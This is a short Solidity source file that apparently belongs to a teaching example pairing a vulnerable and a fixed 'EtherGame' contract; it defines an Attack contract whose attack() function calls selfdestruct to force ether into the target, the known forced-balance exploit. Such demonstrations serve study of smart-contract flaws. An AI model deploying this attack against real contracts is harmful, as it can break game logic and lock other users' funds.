// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable.sol";
import "./Fixed.sol";

contract Attack {
    EtherGame2 etherGame;
    constructor(EtherGame2 _etherGame) {
        etherGame = EtherGame2(_etherGame);
    }
    function attack() public payable {

        address payable addr = payable(address(etherGame));
        selfdestruct(addr);
    }
}
